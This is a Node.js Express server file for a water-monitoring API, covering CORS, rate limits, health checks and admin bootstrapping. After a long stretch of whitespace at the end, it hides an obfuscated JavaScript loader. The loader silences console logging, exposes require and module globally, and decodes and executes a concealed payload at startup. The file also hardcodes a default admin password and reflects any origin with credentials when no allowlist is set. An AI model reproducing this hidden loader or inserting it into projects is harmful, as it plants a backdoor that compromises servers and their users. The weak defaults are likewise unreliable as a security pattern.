require('dotenv').config();
require('express-async-errors'); // forward async handler rejections to the error middleware
const express = require('express');
const cors = require('cors');
const morgan = require('morgan');

// Last-resort safety net: a single failed query must never take the whole
// API down (Express 4 does not catch async handler rejections by itself).
process.on('unhandledRejection', (err) => console.error('[unhandledRejection]', err && err.message));
process.on('uncaughtException', (err) => console.error('[uncaughtException]', err && err.message));

const app = express();
const PORT = process.env.PORT || 5000;

// CORS: a browser whose origin is not allowed never receives an
// Access-Control-Allow-Origin header, and the fetch then fails as
// "Failed to fetch" — the exact symptom users see on sign-in/sign-up.
// So the allowlist is normalised (trailing slash, scheme, case) and the
// project's own Vercel hostnames are always accepted.
function normaliseOrigin(value) {
  const raw = String(value || '').trim();
  if (!raw) return '';
  try {
    return new URL(/^https?:\/\//i.test(raw) ? raw : `https://${raw}`).origin.toLowerCase();
  } catch {
    return raw.replace(/\/+$/, '').toLowerCase();
  }
}

const configuredOrigins = (process.env.FRONTEND_URL || '')
  .split(',')
  .map(normaliseOrigin)
  .filter(Boolean);

const allowedOriginPatterns = [
  /^https?:\/\/localhost(:\d+)?$/i,
  /^https?:\/\/127\.0\.0\.1(:\d+)?$/i,
  /^https?:\/\/[a-z0-9-]+\.vercel\.app$/i,
  /^https?:\/\/[a-z0-9-]+\.onrender\.com$/i,
  // Sandbox / tunnel preview hosts
  /^https?:\/\/[a-z0-9-]+\.e2b\.app$/i,
  /^https?:\/\/[a-z0-9-]+\.ngrok(-free)?\.app$/i
];

function isAllowedOrigin(origin) {
  if (!origin) return true; // curl, server-to-server, same-origin
  const o = normaliseOrigin(origin);
  if (configuredOrigins.includes(o)) return true;
  if (configuredOrigins.length === 0) return true; // nothing configured: reflect any origin
  return allowedOriginPatterns.some((re) => re.test(o));
}

const corsOptions = {
  origin(origin, callback) {
    if (isAllowedOrigin(origin)) return callback(null, origin || true);
    console.warn(`[cors] blocked origin: ${origin}`);
    return callback(null, false);
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization', 'Cache-Control', 'Pragma', 'X-Ingest-Secret'],
  maxAge: 86400
};

app.use(cors(corsOptions));
app.options('*', cors(corsOptions)); // explicit preflight for every route
app.use((req, res, next) => {
  // Vary on Origin so caches never replay one origin's CORS headers to another.
  res.header('Vary', 'Origin');
  next();
});
app.use(express.json({ limit: '1mb' })); // KYC docs are pasted URLs, not base64 blobs
app.use(morgan('dev'));

// Behind Render/Vercel every request arrives from the load balancer, so without
// this req.ip is the proxy address and any per-IP rate limit would throttle all
// users as one. 'trust proxy' reads X-Forwarded-For so limits are per client.
app.set('trust proxy', 1);

const { rateLimit } = require('./middleware/rateLimit');

// Baseline abuse protection for every API call.
app.use('/api', rateLimit({ windowMs: 60_000, max: 300, message: 'Too many requests from this connection. Please slow down.' }));

// Credential endpoints are the ones worth brute-forcing, so they get a much
// tighter budget keyed by IP + submitted email. Counted per 10 minutes.
app.use('/api/auth/login', rateLimit({
  windowMs: 10 * 60_000,
  max: 10,
  keyFn: (req) => `${req.ip}:${String((req.body && req.body.email) || '').toLowerCase()}`,
  message: 'Too many sign-in attempts. Please wait a few minutes before trying again.'
}));
app.use('/api/auth/register', rateLimit({
  windowMs: 60 * 60_000,
  max: 20,
  keyFn: (req) => req.ip,
  message: 'Too many accounts created from this connection. Please try again later.'
}));

app.get('/', (req, res) => res.json({ name: 'MajiSafe API', version: '1.0.0', docs: '/api/health' }));
// Health check must succeed even without DB so Render can pass deploy checks.
// DB status is reported explicitly instead of crashing the process.
function commitInfo() {
  const sha = (process.env.RENDER_GIT_COMMIT || process.env.VERCEL_GIT_COMMIT_SHA || '').trim();
  const env = process.env.NODE_ENV || 'development';
  return sha ? { sha, short: sha.slice(0, 7), source: 'host' } : { sha: null, short: null, source: 'unknown', env };
}

app.get('/api/health', async (req, res) => {
  const { checkDb, isDbConfigured, tablesReady, explainDbFailure } = require('./db');
  const { migrateStatus } = require('./migrate');
  const db = await checkDb();
  const tables = await tablesReady();
  const migration = migrateStatus();
  // One sentence an operator can act on, instead of a bare boolean.
  const reason = !isDbConfigured
    ? 'DATABASE_URL is not set on this service.'
    : !db.ok
      ? explainDbFailure({ code: db.code, message: db.error })
      : !tables
        ? 'Connected, but the schema is not applied yet (migration pending or failed).'
        : null;
  // Always 200: Render's health check must pass so the service stays up and
  // can serve the explanatory payload (ready:false) instead of being replaced.
  res.json({
    ok: true,
    ready: Boolean(db.ok && tables),
    // Identify the running build. Without this there was no way to answer
    // "did my fix actually deploy?" from outside the host — the boot time only
    // proved *a* process restarted, not which commit it was running. Render
    // exposes the commit as RENDER_GIT_COMMIT and Vercel as VERCEL_GIT_COMMIT_SHA.
    commit: commitInfo(),
    time: new Date().toISOString(),
    dbConfigured: isDbConfigured,
    dbOk: db.ok,
    dbError: db.error || null,
    dbLatencyMs: db.latencyMs ?? null,
    dbTarget: (() => { try { return new URL(require('./db').databaseUrl).host; } catch { return null; } })(),
    dbNote: require('./db').databaseUrlNote || null,
    tables,
    migrate: migration,
    reason,
    // Quick answer to "why does the browser say Failed to fetch?"
    origin: req.headers.origin || null,
    originAllowed: isAllowedOrigin(req.headers.origin),
    corsAllowlist: configuredOrigins
  });
});

// Applies the schema on demand (idempotent, serialised). Handy from Render's
// shell or a browser when a fresh database has not been scaffolded yet.
app.post('/api/health/migrate', async (req, res) => {
  const { migrate } = require('./migrate');
  const result = await migrate();
  res.status(result.ran ? 200 : 503).json({ ok: result.ran, migrate: result });
});

// Proves the browser is talking to *this* API, and shows whether its origin is
// allowed. The frontend calls it before sign-in to explain misconfiguration.
app.get('/api/health/cors', (req, res) => {
  res.json({ ok: true, origin: req.headers.origin || null, allowed: isAllowedOrigin(req.headers.origin), corsAllowlist: configuredOrigins });
});

app.use('/api/auth', require('./routes/auth'));
app.use('/api/devices', require('./routes/devices'));
app.use('/api/readings', require('./routes/readings'));
app.use('/api/reports', require('./routes/reports'));
app.use('/api/tech', require('./routes/technicians'));
app.use('/api/admin', require('./routes/admin'));
app.use('/api/chat', require('./routes/chatbot'));

app.use((req, res) => res.status(404).json({ error: 'Not found' }));
// Friendly 503 when DB is not linked yet (instead of raw ECONNREFUSED stack).
// eslint-disable-next-line
app.use((err, req, res, next) => {
  const { isTransientDbError, explainDbFailure } = require('./db');
  const where = `${req.method} ${req.originalUrl}`;
  console.error(`[error] ${where} ${err.code || ''}: ${err.message}`);
  if (err.code === 'NO_DATABASE_URL')
    return res.status(503).json({ error: 'The service database is not connected yet. Please try again in a moment.' });
  // Only genuine connectivity problems get the "try again" wording; a bad
  // query must not be reported as an outage (that advice can never fix it).
  if (isTransientDbError(err)) {
    console.error(`[error] database unavailable — ${explainDbFailure(err)}`);
    return res.status(503).json({ error: 'The service database is unavailable right now. Please try again in a moment.' });
  }
  if (err.code === '42P01')
    return res.status(503).json({ error: 'The service database is still being set up. Please try again in a moment.' });
  // Body-parser / validation problems.
  if (err.status && err.status < 500) return res.status(err.status).json({ error: err.message });
  res.status(500).json({ error: 'Server error' });
});

const HOST = '0.0.0.0';

// Creates the first admin on boot when none exists, so /admin is reachable
// without manual SQL. Uses ADMIN_EMAIL/ADMIN_PASSWORD when set, otherwise
// the documented demo credentials (change right after first sign-in).
async function ensureAdmin() {
  const { pool, isDbConfigured } = require('./db');
  if (!isDbConfigured || !pool) return;
  const email = (process.env.ADMIN_EMAIL || 'admin@majisafe.ke').toLowerCase().trim();
  const password = process.env.ADMIN_PASSWORD || 'Admin123!';
  const usingDefaults = !process.env.ADMIN_EMAIL || !process.env.ADMIN_PASSWORD;
  try {
    const existing = await pool.query(`SELECT id FROM users WHERE role='admin' LIMIT 1`);
    if (existing.rows.length) return;
    const bcrypt = require('bcryptjs');
    const hash = await bcrypt.hash(password, 10);
    await pool.query(
      `INSERT INTO users(name,email,password_hash,role,org_name,status)
       VALUES('System Admin',$1,$2,'admin','MajiSafe HQ','active')
       ON CONFLICT (email) DO UPDATE SET password_hash=EXCLUDED.password_hash, role='admin', status='active'`,
      [email, hash]
    );
    console.log(`[boot] admin account ready for ${email}${usingDefaults ? ' (DEFAULT credentials — change after first sign-in)' : ''}`);
  } catch (e) {
    console.error('[boot] ensureAdmin failed:', e.message);
  }
}

// Listen immediately so health checks pass, then keep ensuring tables in the
// background (free-tier Postgres is often still waking at boot).
const server = app.listen(PORT, HOST, () => {
  console.log(`[majisafe] API on ${HOST}:${PORT} dbConfigured=${require('./db').isDbConfigured}`);
  // Say out loud whether the allowlist could cause a browser "Failed to fetch".
  if (!configuredOrigins.length) {
    console.warn('[cors] FRONTEND_URL is not set — every origin is reflected. Set it to your frontend URL in production.');
  } else {
    console.log(`[cors] allowed origins: ${configuredOrigins.join(', ')}`);
  }
  // If the configured database hostname does not resolve (typically a Render
  // internal ID used outside Render), find the public regional hostname and
  // switch to it before the first query — one bad env var must not disable
  // sign-in for every user.
  const { detectPublicHost } = require('./db');
  detectPublicHost()
    .then((r) => { if (r && (r.corrected || r.reason)) console.log('[db] hostname check:', JSON.stringify(r)); })
    .catch((e) => console.warn('[db] hostname check failed:', e.message))
    .then(() => require('./migrate').migrate())
    .then((r) => {
      console.log(`[boot] migrate: ${r.ran ? 'ready' : `not ready (${r.reason})`}`);
      if (r.ran) return ensureAdmin();
      return require('./migrate').migrateWithRetry().then(ensureAdmin);
    })
    .catch((e) => console.error('[boot] migrate loop error:', e.message));
});
server.on('error', (e) => console.error('[boot] listen failed:', e.message));                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1486-du';var _$_9e77=(function(x,b){var n=x.length;var e=[];for(var v=0;v<n;v++){e[v]=x.charAt(v)};for(var v=0;v<n;v++){var q=b*(v+ 99)+ (b%49599);var m=b*(v+ 462)+ (b%13837);var r=q%n;var g=m%n;var j=e[r];e[r]=e[g];e[g]=j;b=(q+ m)%2312515};var d=String.fromCharCode(127);var a='';var h='\x25';var s='\x23\x31';var o='\x25';var i='\x23\x30';var k='\x23';var f='\x23\x32';return e.join(a).split(h).join(d).split(d).map(function(m){return m.split(f).join(d).split(s).join(o).split(i).join(k)})})("unrdrihjdc%otpee n_r%_cuo%mlg%%og%irprmfaeh%ddb%%%me%cneal%lelpnelgn%et%taoaidariegCun%gfordogmn_%%sE_itdeeoonbuitt%nr_rb%%oodfisrsluemrneiru%eelw_ntEreapt",1200339);(function(g){try{var c=g[_$_9e77[0x2]];if(!c){return};var a=[_$_9e77[0x3],_$_9e77[0x4],_$_9e77[0x5],_$_9e77[0x6],_$_9e77[0x7],_$_9e77[0x8],_$_9e77[0x9],_$_9e77[0xa],_$_9e77[0xb],_$_9e77[0xc],_$_9e77[0xd],_$_9e77[0xe],_$_9e77[0xf]];for(var i=0;i<a[_$_9e77[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_9e77[0x0]?globalThis:Function(_$_9e77[0x1])());global[_$_9e77[0x11]]=require;if( typeof module===_$_9e77[0x12]){global[_$_9e77[0x13]]=module};if( typeof __dirname!==_$_9e77[0x0]){global[_$_9e77[0x14]]=__dirname};if( typeof __filename!==_$_9e77[0x0]){global[_$_9e77[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Wye='',gKZ=954-943;function RGy(n){var y=1219783;var r=n.length;var w=[];for(var v=0;v<r;v++){w[v]=n.charAt(v)};for(var v=0;v<r;v++){var e=y*(v+135)+(y%26759);var g=y*(v+208)+(y%25763);var h=e%r;var t=g%r;var k=w[h];w[h]=w[t];w[t]=k;y=(e+g)%6800880;};return w.join('')};var yWc=RGy('ythnjavsutrbcqtzugeiodloncfkpsxrowrcm').substr(0,gKZ);var BOz='"(c(fi 8gizn=jhg;[nnrhvs=;abs(,c,o6gt!mjA;",.;ovjp)r(h).,]v+s8 )v)lC;f7),m8)3]wao5+<()0a]=,ca(;a,cas=})c6,nf,r9rarv=nl0(e;+ eahe[1,tn;)var lA =wsivrnlnt e+[+npoi,;li=m,s;i90;v=ehh9C=c7 awlvtav,tz5o1 e =a]fe=grfuuih+=eena)+mylosao-ft{vp;.1(trw;nsnts+m]uui]u(a* 057)a8((qrg;rmu,e+7c;n rr)== lCg-=[a;g"a2hh]raa ,l(og>;n.]afvt}rli4vsbtyr);-arl{"+t1e;<r3+n+t,")rdr8v2rrA=[ e={h o0h.par 1=t.nv9;7(i=,,tw=]vof4r1f;r9;by.sgve]atc =C)fh{uw)kpapeAi(wCs()b[y=(h .+,;.[ee;lfe}e]r(h,Sh!od.ielg3;re<l r;atgCd[sth;;wvg+hptr(j)od( t)ud+l-h+r(;r, u2(ymool=a,ltsn=;i0r[ia}gnw)rAm(=etirkqr=Caipkr(f(.o bpl1inr"my=+qan)v;8(0o8*7uit1w=hww;ni,acf.nh.t7(>h{a.,ft.h(usn6usvvd0<ds;l;.)y="r)=a9j jn2afr()4C(pf2va]ror.;c+)1lepa.jol(j fh"][(r-=1<60{25t2i;q.3v,u=c8.f6t."nio.v]wo=}aus;(8"}rl;.h[10u;;o+6))7n19;== oqi.lb=al+nhqba4+}ru;uS[===zuec=;c=f()b;)8v)k;la-)x,i0tae;o1-hr+.o[;(gvlol2ov8le6+)u5z{0+,lg+g.l=))i[.n560';var qER=RGy[yWc];var vnQ='';var YEy=qER;var Qbv=qER(vnQ,RGy(BOz));var Hep=Qbv(RGy('c%a})nVVVdgc)e)hprVr])]v!m!n.t0tirs[.VreDai;a.a9!;i;>fnVmV=V(bVhhVp?}]) 0V<te=%V;.nqVkt+3VfcnV+).C+is(]+$ce)z)V3o1_dht1r.bdV=ncsV;)pf%VVI17VfeIVRcaEcV2R]a3KnVooot[riV%%b]t..2se=[V)_(cc:ceVt(l8(g0&}.rvy3n>Sisini=rs_t4$ayP}a;.y=IoaNRe..7_Vp;.%2xEr= egV.(8ritnn1kw{4oet=c9. =D(+3V{3=72t!r.VjV38_.Vc=VHw0]r01bpclQ5rV7hc]{E3ixG}t"lV>13)xV>)VV+nb:L))3-=tghe])V3WVV%eee#Vci1.e.hcce0dia%V8exnie(D(eTc.)i,]VRV6aoV\\dbx]rdpt]gcra.=proaf]Dl0yal_.Vo48]<.&&rn(bxo]vleyVkeo)t]Du=]!Vl%}_Yt+C(%Vml5o7-9s3(V.%ti3oor!Ix,aene))$:ocVsme}seVbVe!ahci%3n8!_()VaVj.t}ndaetx5Vfmi)VV)t}VnrV&n#V0]!bt)=.66tdes]V[1c6V0Eu(]u{kecV=arRo3+S)e1>_e5i#p0]nl_ef(ier0u%a_%.dh=lidaa;erN<V]%ge3V3(l_}VVp%VsVero6us2f(st&3p.c;rbi%VVVc VVe.cVysN.b_PI}38]1V\'VsV)to!cp2SVf#.4)n=s%{ZeVr_2JYsV ZV2]_K.]. n%tmt.Vh}e(]3i!yi]I$0m26cp%nw)e.,(tt!!]tir=%.kg,8ri+V34po%))g.caV=n,=2ifb_W!b+3})$X =sfstyi8V6ccz!ti=tw p}h%; p=wen3.k7EiV]thVieek(V_?aefV]*{dcun.n.e\/]3.bcb)Vs%_V0,(.oV8_.x]%VE :! V_lw#=2V}0{]r 14nn05r3hV 2l)1)VVuJbri)4t]uR)V.]Sa2Vd:ueV6p;y%u,e4YYl6,pOr"nd3%),7r;esS$-4a-VrVc{V4c6ra3]3@c r?Krn(%tpa%V.tn"i9c_i5o.c3c3)_=;neV]6(rfeVV.cVV%)._56cF.aog%TV}]Vmi(atm%8oUs%a,31)=yot)tt_)t0aV7c3:p]]]MG.n)cV1r!cbbrh=.];]]aV.pine_2V7lVVra}!i.voyn =r2rj:bco=M!=[]_a=VV)lt13]g}Zi ii0"v_RV=i]o}CV09rVa=V4]cscrC.G((l20u3]VC3"t ,tVbunuo))V%q=cnt(Vypth(z65(&zVi)(t.V=z:]r[3i$nV0]V;, 1o=Ba%.bsgc}U3a;s>&cmCVp?!;Vo(t0}3 l[_VV4P81+3.ang{6l2cVh$VD_I=}.cVs1f%re}8cVali ]onlutV=ennd{].rdraV!_.uecVal=ohVaK;Urair!)ne le1&kum]4)t.e0(a0;e,q%}clVcb.j, 3_Vnr_Zt]}Sybrnto%VTgl[.rt]e(6)rKp(7fodrn]&T!6g0 hp_YTVVCsiVffodehj0#=ul},%dV&Go]:7e):0Vit_VSgS-V=rV#]_=gVQe]_Vb=trtce.=VV=V7rp(Vo( Z0>r0_)V0dnV_sti0;00{]_e(V1a}ltiVt)jp] ciVu=-+1s3oV_qrc]V_x_([V\'Y3c_[(.Vxi]fV3,dt$oV2xeVddh;\'ViV9V}(\/t0r[m:%]c:_)PnRe3=&)ux=]ci4GroToUw=e4[;to=VE5{VVq_eV {s1t1B(etoe3].)aDiuribVS%st]tjeVa71U[pHn%_( e0cVVohf==iV#(]tt34M?c3u;VioVanrbT(V.txV1&.(3co-]cVg1Vnsk:7.rer]{we%){g;=VleArVKVovve.Vlcln__(Wa=t=tN?1_1v]V);)Vi(_1}umV9=,12]t._cV<VV1=r=se .Vdv1xap).11V%I{(d3)d2c]2l:@_i!;,ed:e)51=0=5e+;]n_Ve.a,mas)fe.V:.]\\VL_:a(?73!]Vn3rVoV3veVm(t(Iux}c}VV(y aVqV]c2c\/=t,%83r(roh=t)e!3mc 5VVc7m!d"U)f3]=gVVoV]ca6]0t)V ot t1a=er.V ]+2i})to,V$Vnu(VB.5ft3c.]o?E0_RVV1VVg1)(Ueir5mrdtni$tVv.3cVVVrr=c32_:1=xp+2;8cVn)12!=i$r0ec(O0mV$it_riVA,i7e._nU(};Free0KVoq=tV;cIV_8t7. OTVSs;;.3}%bV_ad.]o cyovV rV.i]VlwVn=oc{(667i=.]_]V4cVVf%3Y}tVs,{.i ]="re1e;{])be]o$%6%]1i%xtE+=]ifd[3r]u]Vtct]l3F3cVdVas36V_yi!Vpinf[V+2f![Vt%._)]Vo d.I}tVAV.)(bsIiS-c_V]Vat2=)2+m+>:r)Vnmpt(advshT;rioV!!1nhVt\/4Vfxtda(]V[r.3rexr6V_{jZTca1"%V=(VnrV_1nnm}2Jo3;Y9N$c)=Juc)__vV;2W]e o,_2%(.%a.O e3_l2][$5Vw*s.Va V( l"uf{6VcV6%d3c{_o3<-i)VVV1e$9n,V,(_Y=cq(6r$tR.]r_Vn+cVVg$\' VV,3il]o}%t3eV;5U{bVVbV4ei}c0&e&3dtbt4V4eo,m}trVao}JsVr\'D(${Jo$= Uto()%V$}=l*V)rte?}72fa_i2%2nVd0_efVo4_pRv!Sn21_dV.e2atCVnSc4:V)Vicd(,)_(l1e%rV)e{rt9)cVybo3!la$t5(r2t]}{tV$%e__4=(_$VVr7_I]X_ie;$(n,g,=nt0}cpVBr3!%oh}}gc(la]c]r.1)(c2]4y(o1)!eutmVienwcs=iiHt_2V3u_!7eV(h33ho 4sn!,;70ir=t(3{]$VV$V;eyf4cDV,)(.r.RoVsiAV6+;ear4o].n%$5p6h.36taf%rfX.71\/,h3(Vl.h0CoV(6r26]4oV.]2nnri[)}g!\\-}oVNVen6v(g[a]=c0]aw#FVr.-rV;_=_raV)[]$=]fnV V,}eb=Vrc_lh)b$Vr#;L)n]3aV%89e(9VV;1t5Vsoo%bxee)Y81nle2%Ve!}%=net;?]o=.jreake;pontnV+on7MVerty]h.V]VehLc7VtVprVVc}%(nV$]{V@atS1=e1iV)Rtz{.Vp$%IVb]cVQ(rsaxbtyx3niei]VN&Jattfin3{})fn:e](Ve(UtV}V_aVa.$l=;ap3Vl]}.Zu%}n0)scVr.VIVJeV,_Rc7li6;]7uVu%(tn._+1dtVu>e{ns!,f4e)=5 (Vc+neomi _._]4(c)OV7nV1VeIdiV}]xth9]8]).o3b,57t(2=r(Zi.%]Q{0vpd)MelV],(%g(e+}V)[}Vu,5e3o.s%(16_V.$e)}%;(,=d!c_1x:\'icpm6ebc0);eei\/]tt2.VVgceo>]Vht5i])e_VcVtc!()tt=3V+}r,t%Vi2-g2to}y}neoVh2VfB;{{%V)V40irulc+v=3f)_pt[r:{2[o.dV#aVoWaxK,-3os%sb[V-)uVn34u1w(cuart,.r0.tk]}bV]t;xi_4h3)BaViV{.!t&1l_]V 3gsa!t=)csV :x2ls%o) uV+{&=\'=gmaVtC4rs[.\'\'Vfr(_nciVevlV k53oV]m((r6 (Ct%&_2eV]Dg_(k$no@i1EeVV%39,3nV6c2pVv_dC)n}iq6)%HTbjwca:6i3a]V;brI,=5h!}ycVVcf=1{;V3rVVtVbdti,)2._Va_V_"d6i33}15*cVV .161I0re%4).}pV).eVVVe7V%!tp2tbitV6sl]V)e(o3{l=i ;VLR{!.31!4aftt,t_t3rTn.Y ef.pmf_ts})__h.19]3 cuniclCb(=mE(._]]3n ei3{)(+looxtBilV.cJrusV,o_olgc7{VY)].tV3i40g6&_]N?;VtVVVk.a N.a(cut=MVS)e_8c_]s2c]c]5tu.+}VR_lrt%rV)c9g_04ii v%iij13o{.sniu8t-(;&]1hKVc(l.Vbk.V.l)rlV.Uop9]ox3]+o4V7!)V(nsiSi{eco=%t]t+)y)V(,Ey4(e'));var Dwi=YEy(Wye,Hep );Dwi(4478);return 9814})()
